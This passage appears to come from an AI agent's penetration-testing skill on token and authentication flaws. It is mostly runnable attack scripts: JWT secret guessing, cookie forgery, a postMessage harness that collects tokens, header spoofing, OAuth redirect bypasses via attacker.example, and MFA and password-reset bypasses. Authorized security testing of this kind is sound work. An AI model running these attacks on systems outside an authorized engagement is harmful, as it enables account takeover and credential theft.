    # the concatenation user + ts is byte-identical, so a MAC over it still verifies
    return base64.b64encode((user + ".." + moved + ts + ".." + mac).encode()).decode()

if __name__ == "__main__":
    tok = mint("alice", "1700000001")
    shifted = boundary_shift(tok, 1)
    print("original:", parse(tok))
    print("shifted :", parse(shifted))
    print("same mac:", parse(tok)[2] == parse(shifted)[2])
PY
python3 /tmp/delim.py
```

Apply the same idea to the real cookie: decode it, find the delimiter set (`..`, `|`, `:`, `;`),
move one character of a user-controlled field across the boundary, re-encode, and replay. The MAC
still verifies because the concatenation never changed, while the parsed username did.

```bash
cat > /tmp/cookie_diff.py <<'PY'
import base64, sys

def diff(a, b):
    raw_a = base64.urlsafe_b64decode(a + "=" * (-len(a) % 4))
    raw_b = base64.urlsafe_b64decode(b + "=" * (-len(b) % 4))
    variable = sum(1 for x, y in zip(raw_a, raw_b) if x != y)
    return len(raw_a), len(raw_b), variable, "".join("." if x == y else "*" for x, y in zip(raw_a, raw_b))

if __name__ == "__main__":
    print("len_a len_b variable_bytes pattern:", diff(sys.argv[1], sys.argv[2]))
PY
# capture one cookie per controlled principal, then diff
python3 /tmp/cookie_diff.py "$COOKIE_A" "$COOKIE_B"
```

Four to five variable bytes across two sessions is not a random session id; it is a counter or a
timestamp with a MAC. Enumerate the variable field over a small bracket around your own values and
replay candidate cookies until a second principal's session answers. Stop at one confirmed
acceptance and characterise the field; do not sweep a named user's space.

Weak or default HS256 secrets are the same class of shortcut. `hashcat` (`-m 16500`) and
`jwt-cracker` are operator installs; the in-image loop is a wordlist test with the lab signer.

```bash
python3 - "$TOKEN" > /tmp/weak_hits.txt <<'PY'
import sys
sys.path.insert(0, "/tmp")
import jwtlab
token = sys.argv[1]
words = ["secret", "password", "changeme", "jwt", "key", "test", "admin", "s3cr3t",
         "your-256-bit-secret", "supersecret", "mykey", "token"]
for word in words:
    for candidate in (word.encode(), (word + "\n").encode()):
        try:
            if jwtlab.verify_hs(token, candidate):
                print("HIT", repr(candidate))
        except Exception:
            pass
PY
cat /tmp/weak_hits.txt
# empty string and the empty-string hash are the most common "configured" secret
python3 - "$TOKEN" <<'PY'
import hashlib, sys
sys.path.insert(0, "/tmp")
import jwtlab
token = sys.argv[1]
for candidate in (b"", hashlib.sha1(b"").hexdigest().encode(), hashlib.sha256(b"").hexdigest().encode()):
    print(repr(candidate), "verifies:", jwtlab.verify_hs(token, candidate))
PY
```

Identifier prediction completes this section: a low-entropy selector in a reset, invite or
account-activation flow turns guessing into arithmetic. Place two of your own objects, diff the ids
byte-wise, undo vendor byte order (v1 UUID, ULID, Snowflake, prefixed counters), and bracket a
target between two of your own ids instead of sweeping.

```bash
python3 - <<'PY'
import uuid
# Windows NEWSEQUENTIALID is a v1 UUID with little-endian field order; reverse it
b = bytes.fromhex("2f8a1c4e9b7d1140b7c8a1f20d3e4f50")
print("as stored :", uuid.UUID(bytes=b))
print("v1 decoded:", uuid.UUID(bytes=b[3::-1] + b[5:3:-1] + b[7:5:-1] + b[8:]))
PY
```

## Test 8: Transport and storage leaks

A token that never leaves the correct origin is not stealable. Test the paths out: URL, Referer,
fragment (`#access_token=...` persists in history and is readable from `location.hash`),
`postMessage`, browser storage, mobile storage, and sibling-subdomain cookie scope.

```bash
# does any page put the token in a URL or read it from one?
curl -s "$TARGET" | grep -oE '(access_token|id_token|code)=[A-Za-z0-9._-]+' | head
curl -s "$TARGET/app.js" | grep -nE 'location\.(hash|search)|localStorage|sessionStorage|postMessage' | head -20
# postMessage with a wildcard targetOrigin in the emit direction
curl -s "$TARGET/app.js" | grep -nE "postMessage\([^)]*,\s*['\"]\*['\"]" | head
```

The decisive reproduction for a wildcard emitter needs a browser as the opener. Serve the harness
from a host the browser under test can reach (same lab network is usually enough), open the target
page from it, and read what arrives.

```bash
cat > /tmp/pm_harness.html <<'HTML'
<!doctype html><meta charset="utf-8"><pre id="log"></pre><script>
const log = (m) => document.getElementById("log").textContent += m + "\n";
window.addEventListener("message", (e) => {
  log("origin=" + e.origin);
  log(JSON.stringify(e.data).slice(0, 2000));
  fetch("/collect", {method: "POST", body: JSON.stringify({origin: e.origin, data: e.data})});
});
document.getElementById("log").textContent = "open a popup from here\n";
window.popup = window.open("https://app.example/legacy/feeder.html");
</script>
HTML
(cd /tmp && nohup python3 -m http.server 8098 >/tmp/pm.log 2>&1 &)
# platform: browser_session(action="open"), then navigate to http://127.0.0.1:8098/pm_harness.html
# and read the message content from the page log / the /collect request in traffic
```

For a fragment or Referer leak, the proof is the same shape: the value appears in a request the
attacker can read. When the only available evidence is the code path (the page reads
`location.hash`, or an outbound request is built from it), record the fact as `inferred` and keep
the code line in the evidence.

`localStorage` replay is proven with curl, not with a browser: the token is a bearer value, so
presenting it as a header is the same primitive the app performs.

```bash
# captured from recorded traffic or from the postMessage dump; replay as the app would
curl -s -H "Authorization: Bearer $STORAGE_TOKEN" "$TARGET/api/admin/console" \
  -o /tmp/admin.html -w '%{http_code} %{size_download}\n'
grep -oE '<title>[^<]+' /tmp/admin.html
```

Cookie scope and tossing are tested server-side by sending both cookies and observing which value
the server uses; browser precedence only decides the order and can be confirmed once the server
behaviour is known.

```bash
curl -s -H "Cookie: session=$LEGIT; session=$ATTACKER" "$TARGET/api/me" -o /tmp/toss1 -w 'legit-first %{http_code}\n'
curl -s -H "Cookie: session=$ATTACKER; session=$LEGIT" "$TARGET/api/me" -o /tmp/toss2 -w 'attacker-first %{http_code}\n'
cmp -s /tmp/toss1 /tmp/toss2 && echo "server ignores order" || echo "server picks a value by order"
```

Mobile surfaces use the image's own tools: `jadx`, `apktool` and `aapt` on the APK, `strings` and
`grep` on extracted artifacts. Device-side storage extraction needs a device path the engagement
provides (backup or file access); the image itself ships no `adb`.

```bash
jadx -d /tmp/apk-src app.apk >/dev/null 2>&1
grep -rhoE 'https?://[a-zA-Z0-9._/-]+' /tmp/apk-src | sort -u | head -30
grep -rnE 'AIza[0-9A-Za-z_-]{35}|client_id|google_api_key|api[_-]?key' /tmp/apk-src | head -20
unzip -p app.apk classes.dex | strings | grep -E 'eyJ[A-Za-z0-9_-]{10,}|AIza[0-9A-Za-z_-]{35}' | head
```

Certificate pinning bypass (Frida/objection) is an operator install and is absent from the image.
It is not required for token work: the same hosts, keys and endpoints are in the APK static
artifacts above. Record a pinning step as blocked only when the evidence genuinely exists solely
in live traffic you cannot reach.

## Test 9: Proof-of-possession binding

A correctly signed token with `cnf` is not a bearer token. Read the confirmation claim first:
`cnf.jkt` is a DPoP JWK thumbprint, `cnf.x5t#S256` is a client-certificate thumbprint. Then run the
controlled negatives: the same token with no proof, and with a different controlled key's proof.

```bash
python3 - "$TOKEN" <<'PY'
import sys
sys.path.insert(0, "/tmp")
import jwtlab
claims = jwtlab.decode(sys.argv[1])[1]
print("cnf:", claims.get("cnf"), "| typ:", jwtlab.decode(sys.argv[1])[0].get("typ"))
PY
cat > /tmp/dpop.js <<'JS'
const c = require("crypto"), fs = require("fs");
const b64e = (b) => Buffer.from(b).toString("base64url");
const [url, method, keyFile] = process.argv.slice(2);
const {publicKey, privateKey} = keyFile
  ? {publicKey: c.createPublicKey(fs.readFileSync(keyFile)), privateKey: c.createPrivateKey(fs.readFileSync(keyFile))}
  : c.generateKeyPairSync("ec", {namedCurve: "P-256"});
const jwk = publicKey.export({format: "jwk"});
const thumb = c.createHash("sha256")
  .update(JSON.stringify({crv: jwk.crv, kty: jwk.kty, x: jwk.x, y: jwk.y})).digest("base64url");
const header = {typ: "dpop+jwt", alg: "ES256", jwk: {kty: jwk.kty, crv: jwk.crv, x: jwk.x, y: jwk.y}};
const claims = {htu: url, htm: method, iat: Math.floor(Date.now() / 1000),
                jti: c.randomBytes(12).toString("hex")};
const input = b64e(JSON.stringify(header)) + "." + b64e(JSON.stringify(claims));
const proof = input + "." + c.sign("sha256", Buffer.from(input), {key: privateKey, dsaEncoding: "ieee-p1363"}).toString("base64url");
console.log(JSON.stringify({thumb, proof}));
JS
PROOF=$(node /tmp/dpop.js "$TARGET/api/me" GET | jq -r .proof)
THUMB=$(python3 - "$PROOF" <<'PY'
import base64, hashlib, json, sys
head = json.loads(base64.urlsafe_b64decode(sys.argv[1].split(".")[0] + "=="))
jwk = head["jwk"]
print(hashlib.sha256(json.dumps({"crv": jwk["crv"], "kty": jwk["kty"],
                                 "x": jwk["x"], "y": jwk["y"]},
                                separators=(",", ":")).encode()).hexdigest())
PY
)
echo "proof thumbprint (hex): $THUMB"
curl -s -o /dev/null -w 'with-proof      %{http_code}\n' -H "Authorization: DPoP $TOKEN" -H "DPoP: $PROOF" "$TARGET/api/me"
curl -s -o /dev/null -w 'no-proof        %{http_code}\n' -H "Authorization: DPoP $TOKEN" "$TARGET/api/me"
curl -s -o /dev/null -w 'wrong-key-proof %{http_code}\n' -H "Authorization: DPoP $TOKEN" \
  -H "DPoP: $(node /tmp/dpop.js "$TARGET/api/me" GET | jq -r .proof)" "$TARGET/api/me"
curl -s -o /dev/null -w 'wrong-htu       %{http_code}\n' -H "Authorization: DPoP $TOKEN" \
  -H "DPoP: $(node /tmp/dpop.js https://wrong.example/x GET | jq -r .proof)" "$TARGET/api/me"
curl -s -o /dev/null -w 'replayed-proof  %{http_code}\n' -H "Authorization: DPoP $TOKEN" -H "DPoP: $PROOF" "$TARGET/api/me"
```

mTLS is the same negative set with certificates: a request with the token and no client certificate
must fail when `cnf.x5t#S256` is bound, and a request with a different controlled certificate must
also fail.

```bash
curl -s --cert /tmp/attacker-client.pem --key /tmp/attacker-client.key "$TARGET/api/me" -o /dev/null -w 'own-cert %{http_code}\n'
curl -s "$TARGET/api/me" -o /dev/null -w 'no-cert  %{http_code}\n'
curl -s --cert /tmp/other-client.pem --key /tmp/other-client.key "$TARGET/api/me" -o /dev/null -w 'other-cert %{http_code}\n'
```

Gateway forwarding is tested by sending a certificate or identity header that contradicts the token
through an authorized external path, then observing which identity the backend uses. Do not infer a
required binding from the presence of JWT alone, and test DPoP `jti`/`iat`/nonce validation
separately from access-token expiry: passing one does not validate the other. Record the token
confirmation value, the proof or certificate identity, and the unauthorized protected result.

## Test 10: Cross-service, gateway and non-HTTP paths

One token, many verifiers. Build the matrix and let it find the consumer that checks the least.

```bash
cat > /tmp/cross_use.sh <<'SH'
#!/bin/bash
# usage: cross_use.sh <label> <token> <url1> [url2 ...]
label=$1; token=$2; shift 2
for url in "$@"; do
  code=$(curl -s -o /tmp/x.out -w '%{http_code}' -H "Authorization: Bearer $token" "$url")
  printf '%-12s %-3s %-8s %s\n' "$label" "$code" "$(wc -c < /tmp/x.out)" "$url"
done
SH
chmod +x /tmp/cross_use.sh
/tmp/cross_use.sh access "$ACCESS_TOKEN" "$TARGET/api/me" "$TARGET/api/admin/users" "$INTERNAL_SERVICE/api/me"
/tmp/cross_use.sh id-token "$ID_TOKEN" "$TARGET/api/me" "$TARGET/api/admin/users"
/tmp/cross_use.sh other-tenant "$TENANT_B_TOKEN" "$TENANT_A_HOST/api/me" "$TENANT_A_HOST/api/settings"
```

Gateway identity headers are trusted when the edge is bypassable or a direct backend route exists.
Send the token and a contradicting identity header, and note which one wins.

```bash
for h in X-User-Id X-User X-Role X-Username X-Forwarded-User X-Remote-User X-Organization X-Tenant-Id; do
  printf '%-18s ' "$h"
  curl -s -o /tmp/h.out -w '%{http_code} %{size_download}\n' \
    -H "Authorization: Bearer $LOW_TOKEN" -H "$h: 1" "$TARGET/api/me"
done
# contradictory identity next to the token: which value does the backend use?
curl -s -H "Authorization: Bearer $LOW_TOKEN" -H "X-User-Id: $ADMIN_USER_ID" "$TARGET/api/admin/users" -o /tmp/who.out -w 'spoofed-id %{http_code}\n'
grep -oE '"role"[^,}]*|"email"[^,}]*' /tmp/who.out | head -3
```

Async consumers are a separate verifier: a worker that consumes a queued message or a webhook and
performs a privileged action rarely re-checks the actor. Test by creating the job as the ordinary
principal and finalizing or approving it as a different session, and by replaying the webhook or
task endpoint after the job's authorization context has ended.

```bash
curl -s -X POST "$TARGET/api/exports" -H "Authorization: Bearer $LOW_TOKEN" \
  -H 'Content-Type: application/json' -d '{"scope":"admin"}' -o /tmp/job.json -w 'create %{http_code}\n'
JOB=$(jq -r '.id' /tmp/job.json)
curl -s -X POST "$TARGET/api/exports/$JOB/finalize" -H "Authorization: Bearer $OTHER_TOKEN" \
  -o /tmp/fin.json -w 'finalize-other %{http_code}\n'
curl -s "$TARGET/api/exports/$JOB" -H "Authorization: Bearer $LOW_TOKEN" | head -c 400
```

Cross-tenant JWKS is a forgery test with a tenant selector: create two tenants you own, then present
tenant A's token to tenant B's host (or Host header) and see whether the verifier resolves keys by
the token's tenant or by the request's tenant.

```bash
curl -s -o /dev/null -w 'A-token-at-B %{http_code}\n' -H "Authorization: Bearer $TENANT_A_TOKEN" "$TENANT_B_HOST/api/me"
curl -s -o /dev/null -w 'B-token-at-B %{http_code}\n' -H "Authorization: Bearer $TENANT_B_TOKEN" "$TENANT_B_HOST/api/me"
curl -s -o /dev/null -w 'host-swap    %{http_code}\n' -H "Authorization: Bearer $TENANT_A_TOKEN" \
  -H "Host: $TENANT_B_HOST" "$TENANT_A_HOST/api/me"
```

gRPC and WebSocket handlers on the same service may skip the check the REST path enforces.
`grpcurl` is an operator install; the in-image path is a hand-built protocol frame.

```bash
# gRPC unary over HTTP/2: 1 flag byte + 4 length bytes + protobuf payload
python3 - <<'PY'
import struct
pb = bytes.fromhex("0801")   # field numbers come from the client proto in the APK or JS bundle
open("/tmp/grpc_req.bin", "wb").write(struct.pack(">BI", 0, len(pb)) + pb)
PY
curl -s --http2-prior-knowledge "$TARGET/pkg.Service/Method" \
  -H 'content-type: application/grpc' -H 'te: trailers' \
  -H "Authorization: Bearer $LOW_TOKEN" --data-binary @/tmp/grpc_req.bin \
  -o /tmp/grpc_resp.bin -D /tmp/grpc_headers.txt
grep -i 'grpc-status\|grpc-message' /tmp/grpc_headers.txt
python3 - <<'PY'
import struct
raw = open("/tmp/grpc_resp.bin", "rb").read()
if len(raw) >= 5:
    flag, ln = struct.unpack(">BI", raw[:5])
    print("compressed", flag, "len", ln, "payload", raw[5:5 + ln].hex()[:400])
PY
```

The trailer fields may not appear in the header dump on every curl build; a 200 with a parseable
frame is transport-level acceptance, and the frame payload or the state change is the effect. When
the method needs fields the client does not send, take the field numbers from the proto shipped in
the APK or JS bundle rather than guessing.

A WebSocket handshake that authenticates once and then trusts every message is the other half. The
probe below completes the handshake, sends one privileged event as a frame, and prints the reply;
it is stdlib only, so it runs wherever `python3` does.

```bash
cat > /tmp/ws_probe.py <<'PY'
import base64, json, os, socket, ssl, struct, sys

def handshake(host, port, path, tls, headers):
    s = socket.create_connection((host, port), timeout=10)
    if tls:
        s = ssl.create_default_context().wrap_socket(s, server_hostname=host)
    key = base64.b64encode(os.urandom(16)).decode()
    req = [f"GET {path} HTTP/1.1", f"Host: {host}", "Upgrade: websocket",
           "Connection: Upgrade", f"Sec-WebSocket-Key: {key}", "Sec-WebSocket-Version: 13"]
    req += [f"{k}: {v}" for k, v in headers]
    s.sendall(("\r\n".join(req) + "\r\n\r\n").encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        buf += s.recv(4096)
    head, rest = buf.split(b"\r\n\r\n", 1)
    return s, head.decode(errors="replace"), rest

def frame(payload):
    data = payload.encode() if isinstance(payload, str) else payload
    mask, hdr = os.urandom(4), bytes([0x81])
    hdr += bytes([0x80 | len(data)]) if len(data) < 126 else bytes([0x80 | 126]) + struct.pack(">H", len(data))
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))

def read_frame(s, rest=b""):
    buf = rest
    while len(buf) < 2:
        buf += s.recv(4096)
    ln, off = buf[1] & 0x7F, 2
    if ln == 126:
        while len(buf) < 4:
            buf += s.recv(4096)
        ln, off = struct.unpack(">H", buf[2:4])[0], 4
    while len(buf) < off + ln:
        buf += s.recv(4096)
    return buf[off:off + ln], buf[off + ln:]

if __name__ == "__main__":
    host, port, path, message = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
    auth = sys.argv[5] if len(sys.argv) > 5 else ""
    headers = [("Cookie", auth)] if auth else []
    s, head, rest = handshake(host, port, path, port in (443, 8443), headers)
    print(head.splitlines()[0])
    s.sendall(frame(message))
    payload, _ = read_frame(s, rest)
    print("reply:", payload.decode(errors="replace")[:1500])
    s.close()
PY
python3 /tmp/ws_probe.py app.example 443 /ws '{"action":"admin:impersonate","user":"account-b"}' "session=$LOW_TOKEN"
```

Direct-to-service access completes the transport set: internal-only services reached by port
forward, debug proxy, exposed management port or SSRF often assume network-level isolation and skip
authentication entirely. Enumerate the service port with the shipped `nmap`, then probe it with
`curl` and no credential.

## Test 11: OAuth and OIDC flow attacks

Flow mechanics are owned by oauth-oidc-attacks: it carries the redirect_uri bypass list, PKCE
downgrade procedure, state analysis, code-theft vectors and provider quirks. This skill keeps only
the tests that decide whether a token ends up minted for the wrong party, because that is what the
token-verification finding needs. Run the decisive issuance checks here, then take the full flow
procedure from the owner.

| Mechanism | What it establishes here | Owner procedure |
|---|---|---|
| `redirect_uri` plus open redirect chain | A code or token that leaks via Referer on a trusted host is a token-theft primitive; bypasses include a `continue=`/`next=`/`return_url=` parameter on the trusted host, path-prefix and double-encoded traversal (`%252%0DE`), userinfo (`https://trusted@attacker.example/`), fragment (`https://attacker.example#trusted.example`) and a sibling subdomain | oauth-oidc-attacks, redirect_uri manipulation |
| Client impersonation | A legitimate `client_id` from a desktop plugin or mobile app makes the consent screen trusted and issues a token for the attacker's surface | oauth-oidc-attacks, token attacks |
| OIDC mix-up | One IdP's code or token accepted in another IdP's flow means the issuer term is not bound to the flow | oauth-oidc-attacks, discovery endpoint abuse |
| Scope over-permission | A first-party token carries scopes far beyond the issuing surface's needs | oauth-oidc-attacks, scope escalation |
| Device code phishing | A device code displayed by the attacker gets a token for the attacker's device after victim approval; test scope widening and `user_code` entropy | oauth-oidc-attacks, testing methodology |
| Implicit flow downgrade | Forcing `response_type=token` exposes the token in the fragment | oauth-oidc-attacks, redirect_uri manipulation |
| Authorization code injection | An attacker's code swapped into a victim callback works when `state` or PKCE is missing | oauth-oidc-attacks, state parameter attacks |
| APK credential extraction | `client_id`, `google_api_key`, cert SHA1 and deep-link hosts from the APK are the OAuth client inventory | Test 8 above |

```bash
AUTH_BASE=$(curl -s "$TARGET/.well-known/openid-configuration" | jq -r .authorization_endpoint)
REDIRECT=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "https://app.example/callback")
STATE=$(python3 -c 'import secrets;print(secrets.token_urlsafe(16))')
AUTH="$AUTH_BASE?response_type=code&client_id=$CLIENT_ID&redirect_uri=$REDIRECT&scope=openid%20profile&state=$STATE"
# response_type flip: does the token-bearing response still issue for a type the RP does not expect?
for rt in token id_token "code id_token" "id_token token"; do
  printf '%-16s ' "$rt"
  curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' --get "$AUTH_BASE"     --data-urlencode "response_type=$rt" --data-urlencode "client_id=$CLIENT_ID"     --data-urlencode "redirect_uri=$REDIRECT" --data-urlencode "scope=openid" --data-urlencode "state=$STATE"
done
# PKCE downgrade: exchange the code with no verifier, then with a plain verifier
curl -s -X POST "$TARGET/token" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "grant_type=authorization_code&code=$CODE&redirect_uri=$REDIRECT&client_id=$CLIENT_ID" \
  -o /tmp/exchange.json -w 'no-verifier %{http_code}\n'
jq -c '{error, token: (.access_token != null)}' /tmp/exchange.json
# state replay and removal: the code stays valid across sessions when state is not bound
curl -s -o /dev/null -w 'replayed-state %{redirect_url}\n' "$AUTH"
curl -s -o /dev/null -w 'no-state       %{redirect_url}\n' "${AUTH/&state=$STATE/}"
# device code: poll interval, user_code entropy and scope widening on approval
DEVICE=$(curl -s -X POST "$TARGET/device/code" -d "client_id=$CLIENT_ID&scope=openid")
echo "$DEVICE" | jq -c '{device_code: (.device_code|length), user_code, interval, expires_in}'
# scopes the token actually receives versus the consent screen
curl -s -X POST "$TARGET/token" -d "client_id=$PLUGIN_CLIENT_ID&grant_type=client_credentials&scope=openid" \
  | jq -c '{scope, expires_in, token_present: (.access_token != null)}'
# Host-header poisoning of the callback the RP builds
curl -s -o /dev/null -w 'host-poison %{redirect_url}\n' -H "Host: attacker.example" \
  "$TARGET/oauth/start?client_id=$CLIENT_ID"
# consent as a state-changing decision: submit it with the anti-CSRF field junked
curl -s -X POST "$TARGET/Consent/Update" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d "client_id=$CLIENT_ID&scope=wl.basic%20wl.offline_access&ru=$REDIRECT&canary=hacks_go_here" \
  -o /tmp/consent.out -w 'consent %{http_code} %{size_download}\n'
grep -oE 'access_token=[A-Za-z0-9._-]+' /tmp/consent.out | head -1
```

The unhappy branches matter as much as the success path: drive the deny and error branches and watch
where they redirect, because they often skip the `redirect_uri` validation the success branch
applies. That block is in oauth-oidc-attacks; the token-level question here is only whether a
credential is issued and where it lands.

## Test 12: Transitional auth flows

Transitional flows sit between unauthenticated and authenticated state, and they are the highest
yield part of this class. Test every endpoint three ways: with no session, with a partial session,
and with a full session, then repeat with a token from your second account.

```bash
# password reset: does the response carry the token, and is the token single use?
curl -s -X POST "$TARGET/api/password/reset" -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox@example.test"}' -o /tmp/reset.json -w 'reset %{http_code} %{size_download}\n'
grep -oiE '(token|code|key)["=: ]+[A-Za-z0-9._-]{12,}' /tmp/reset.json | head
# read the mailbox through the platform instead of a mail client
# obsidra_test_account(action="email_check", email="lab-mailbox@example.test",
#   subject_contains="reset", link_regex="https?://app\\.example/[^\\s]+", otp_regex="[0-9]{6}")
# naked write endpoint: email plus new password, no reset token at all
curl -s -X POST "$TARGET/savepassword" -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'email=account-b@example.test&password=New-Passw0rd-1' \
  -o /tmp/naked.out -w 'savepassword %{http_code} %{size_download}\n'
# challenge endpoint with the session cookie dropped: replay the challenge token alone
curl -s -X POST "$TARGET/api/challenge" -H 'Content-Type: application/json' \
  -d "{\"token\":\"$CHALLENGE_TOKEN\"}" -o /tmp/challenge.out -w 'no-session %{http_code} %{size_download}\n'
head -c 400 /tmp/challenge.out
```

The MFA bypass test is server-state, not client theatre. Fail the OTP, keep the cookies, and call
the endpoint that is supposed to be reachable only after OTP success.

```bash
curl -s -c /tmp/mfa.cookies -b /tmp/mfa.cookies -X POST "$TARGET/api/mfa/verify" \
  -H 'Content-Type: application/json' -d '{"code":"000000"}' \
  -o /tmp/mfa_fail.json -w 'bad-otp %{http_code} %{size_download}\n'
curl -s -b /tmp/mfa.cookies "$TARGET/api/account/security" -o /tmp/postgate.json \
  -w 'post-gate %{http_code} %{size_download}\n'
head -c 400 /tmp/postgate.json
# the branching field, if a client-side gate exists at all: diff a valid and an invalid response
curl -s -X POST "$TARGET/api/mfa/verify" -H 'Content-Type: application/json' -d "{\"code\":\"$VALID_OTP\"}" -o /tmp/mfa_ok.json
diff <(jq -S . /tmp/mfa_fail.json) <(jq -S . /tmp/mfa_ok.json) | head -20
```

If the post-gate endpoint answers with the failed session, the server never recorded the verdict and
the entire OTP is decorative; report the direct call, not a tampered browser response. If it
refuses, the gate is server-side and the remaining tests are flow reorder (complete step 2 before
step 1 on your own account) and code reuse across accounts.

OTP enforcement needs rate, single-use and TTL checks, plus the aggregation question: when the rate
limit key is client-controlled (`device_id`, `X-Forwarded-For`, cookie value), many accounts share
one code space and the probability of guessing some account's code rises with the number of
accounts you are allowed to try.

```bash
# ten probes prove the lockout policy without becoming a brute-force sweep
for i in $(seq 1 10); do
  printf 'attempt %02d ' "$i"
  curl -s -o /tmp/otp.out -w '%{http_code} %{size_download}\n' -X POST "$TARGET/api/verify" \
    -H 'Content-Type: application/json' -d '{"code":"000000","device_id":"lab-device-1"}'
done
grep -c 'lock\|too many\|attempts' /tmp/otp.out || true
```

The aggregation math is arithmetic, not a sweep: if one attempt against a 6-digit code succeeds
with probability p, and the rate limit is per device while the code space is shared across N
accounts, then a per-account-limited attacker who controls the device key can spend the same budget
across N identities for roughly N times the success probability per window. State N, the code
space, the window and the observed per-window attempt allowance; do not run the sweep.

Email change, account merge and magic links are the same shape: a change that should require proof
of control of the new address is accepted before the proof completes, or the proof of one identifier
authorizes a change to another.

```bash
curl -s -b /tmp/session.txt -X POST "$TARGET/api/account/email" -H 'Content-Type: application/json' \
  -d '{"email":"lab-mailbox@example.test"}' -o /tmp/email.out -w 'email-change %{http_code}\n'
curl -s -b /tmp/session.txt "$TARGET/api/me" | jq -c '{email, email_verified}'
# magic link: replay the same link twice, open it in a different browser session, and time the TTL
curl -s -o /dev/null -w 'magic-replay %{http_code} %{redirect_url}\n' "$MAGIC_LINK"
curl -s -o /dev/null -w 'magic-second-session %{http_code} %{redirect_url}\n' "$MAGIC_LINK"
```

Remember-me and long-lived cookies are replayed after logout and after password change; a cookie
that survives both is a durable second password. Minimum-input probing belongs here too: submit the
form with only an identifying field, blank optional fields, and absent parameters, and observe
whether a session or a data response appears before any proof of ownership.

## Test 13: Federation and CI/CD token surfaces

Federated trust multiplies the issuer set, and CI tokens are credentials with a lifetime outside the
app. Both are tested as acceptance-path questions: which issuers, audiences and keys does the
consumer accept, and what can the holder do.

```bash
# enumerate identity providers from metadata and from the login page
curl -s "$TARGET/.well-known/openid-configuration" | jq -c '{issuer, scopes_supported}'
curl -s "$TARGET/login" | grep -oiE '(accounts\.google|login\.microsoftonline|github\.com|okta|auth0|facebook)[^"'"'"' ]*' | sort -u
# IdP mix-up: start a flow with IdP B, swap the state/code to IdP A's authorize endpoint
curl -s -o /dev/null -w 'idp-swap %{http_code} %{redirect_url}\n' "$IDP_B_AUTH?client_id=$CLIENT_ID&redirect_uri=$REDIRECT&response_type=code"
# stale or legacy redirect rules: historical callback hosts and old path prefixes
for ru in "https://legacy.app.example/callback" "https://old.app.example/accounts_center/callback" \
          "https://app.example/accounts_center/callback"; do
  curl -s -o /dev/null -w "$ru -> %{http_code}\n" --get "$AUTH_BASE" \
    --data-urlencode "response_type=code" --data-urlencode "client_id=$CLIENT_ID" \
    --data-urlencode "redirect_uri=$ru" --data-urlencode "scope=openid"
done
```

SAML and XML federation ends are handed to saml-security after this point; the token-level tests
above already cover the OIDC half.

CI/CD token flows are tested on repositories you are authorized to touch:

```bash
# workflow tokens: the permissions actually granted to a job in the target repo
curl -s -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user | jq '{login, id}'
curl -s -H "Authorization: Bearer $GITHUB_TOKEN" "https://api.github.com/repos/$ORG/$REPO/actions/runs?per_page=1" | jq '.workflow_runs[0] | {id, event, head_branch}'
# OIDC federation: request an id token for a cloud audience from inside the workflow, then exchange it
curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.googleapis.com"
# then exchange the JWT at the cloud STS (audience and subject condition decide the blast radius)
curl -s -X POST "https://sts.googleapis.com/v1/token" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange&audience=//iam.googleapis.com/projects/$PROJECT_NUMBER/locations/global/workloadIdentityPools/$POOL/providers/$PROVIDER&subject_token=$OIDC_TOKEN&subject_token_type=urn:ietf:params:oauth:token-type:jwt&requested_token_type=urn:ietf:params:oauth:token-type:access_token" \
  | jq -c '{access_token: (.access_token != null), expires_in}'
```

The CI mechanisms that produce these tokens are owned by ci-oidc-trust and cicd-security; the tests
that belong here are the token acceptance ones: replay a token from one workflow or repository at a
second service, check whether `pull_request_target` runs code with base-repo secrets, and check
whether a label gate can be satisfied by an auto-labeler driven by attacker-controlled PR text.

## Test 14: Backend platform trust

When the app is a thin client over Firebase, Supabase, Hasura or Amplify, the platform's server-side
rules are the authorization. Fingerprint the platform from the bundle, then query its REST API
directly with a token any authenticated user can obtain.

```bash
# fingerprint from the bundle
curl -s "$TARGET/app.js" | grep -oE '(firebaseio\.com|firebasestorage\.googleapis\.com|supabase\.co|hasura|amplifyapp\.com|[a-z0-9-]+\.firebaseapp\.com)' | sort -u
# Firebase Realtime Database: any valid ID token, then read a path
curl -s "https://$PROJECT.firebaseio.com/users.json?auth=$ID_TOKEN" -o /tmp/rtdb.json -w 'rtdb %{http_code} %{size_download}\n'
head -c 300 /tmp/rtdb.json
# Firebase Storage: list and download with any authenticated token
curl -s "https://firebasestorage.googleapis.com/v0/b/$BUCKET/o" -H "Authorization: Bearer $ID_TOKEN" \
  | jq -r '.items[].name' | head -20
curl -s -o /tmp/obj.bin -w 'download %{http_code} %{size_download}\n' \
  "https://firebasestorage.googleapis.com/v0/b/$BUCKET/o/$OBJECT?alt=media" -H "Authorization: Bearer $ID_TOKEN"
# custom token minting: a misconfigured cloud function exposing the Firebase Admin SDK createCustomToken()
curl -s -X POST "$TARGET/api/mintCustomToken" -H 'Content-Type: application/json' \
  -d '{"uid":"account-b-uid"}' | jq -c '{custom_token: (.customToken != null)}'
# Supabase and Hasura: the anon key plus any user token
curl -s "$SUPABASE_URL/rest/v1/users?select=*" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $USER_TOKEN" | head -c 400
curl -s -X POST "$HASURA_URL/v1/graphql" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $USER_TOKEN" -d '{"query":"{ users { id email } }"}' | head -c 400
```

`request.auth != null` is authentication, not authorization: an authenticated principal passing the
rule is not the same as the right principal passing it. Datastore or database exports co-located
with user content show up in bucket listings as `*/all_namespaces/all_kinds/output-*` folder
patterns; list the bucket and read the export names before assuming the bucket only holds what the
UI shows.

## Adjacent surfaces this skill touches once

| Surface | Claim to test | Procedure |
|---|---|---|
